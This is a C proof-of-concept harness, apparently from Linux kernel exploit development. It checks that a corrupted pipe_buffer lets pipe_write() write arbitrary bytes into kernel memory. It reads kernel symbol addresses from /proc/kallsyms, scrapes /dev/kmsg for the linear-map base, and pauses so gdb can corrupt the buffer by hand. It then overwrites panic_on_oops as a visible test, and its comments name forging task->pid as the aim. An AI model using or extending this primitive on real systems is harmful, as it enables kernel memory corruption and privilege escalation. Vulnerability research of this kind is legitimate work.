/* Validate the byte-granular write: corrupt pipe_buffer.{page,offset,len} so
 * that pipe_write()'s merge branch (buf->ops->can_merge == 1) copies our user
 * bytes into an arbitrary kernel page at an arbitrary offset.
 *
 * The observable target is the global `panic_on_oops` (int, readable through
 * /proc/sys/kernel/panic_on_oops).  We set it to 7, which is harmless (still
 * nonzero) and visible from userspace.
 *
 * gdb does the poke at the second pipe_write() entry, standing in for the
 * rb_erase primitive.  This is the operation that `*(T)=V` cannot do (it can
 * only store pointer-sized values and always performs a collateral
 * __rb_change_child store), and it is what makes `task->pid = 0` viable.
 */
#define _GNU_SOURCE
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static unsigned long ksym(const char *name)
{
	FILE *f = fopen("/proc/kallsyms", "r");
	if (!f)
		return 0;
	char line[256], sym[160], t;
	unsigned long long a;
	unsigned long r = 0;
	while (fgets(line, sizeof line, f))
		if (sscanf(line, "%llx %c %159s", &a, &t, sym) == 3 &&
		    !strcmp(sym, name)) { r = a; break; }
	fclose(f);
	return r;
}

static int read_panic(void)
{
	int v = -1;
	FILE *f = fopen("/proc/sys/kernel/panic_on_oops", "r");
	if (f) { if (fscanf(f, "%d", &v) != 1) v = -1; fclose(f); }
	return v;
}

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[pw] anon_pipe_buf_ops=%#lx panic_on_oops=%#lx\n",
	       ksym("anon_pipe_buf_ops"), ksym("panic_on_oops"));
	printf("[pw] panic_on_oops before = %d\n", read_panic());
	/* Linear-map base: the kernel prints it in the "memory :" boot line.
	 * Needed because the target symbol lives in the image map and must be
	 * reached through its linear alias. */
	{
		int k = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
		if (k >= 0) {
			char b[4096];
			ssize_t n;
			while ((n = read(k, b, sizeof b - 1)) > 0) {
				b[n] = 0;
				if (strstr(b, "memory") && strstr(b, "0x"))
					printf("[pw] kmsg: %s", b);
			}
			close(k);
		}
	}
	printf("[pw] PIPE-HOLD attach gdb now (8s)\n");
	sleep(8);

	int p[2];
	if (pipe(p) != 0) { perror("pipe"); return 1; }
	if (write(p[1], "A", 1) != 1) { perror("write1"); return 1; }
	printf("[pw] write1 done (bufs[0] created, len=1) -- gdb poke window (25s)\n");
	sleep(25);

	int r = (int)write(p[1], "\x07\x00\x00\x00", 4);
	printf("[pw] write2 (merge) = %d\n", r);
	printf("[pw] panic_on_oops after  = %d %s\n", read_panic(),
	       read_panic() == 7 ? "MBYTE-WRITE-OK" : "no-change");
	printf("[pw] DONE\n");
	sleep(2);
	return 0;
}
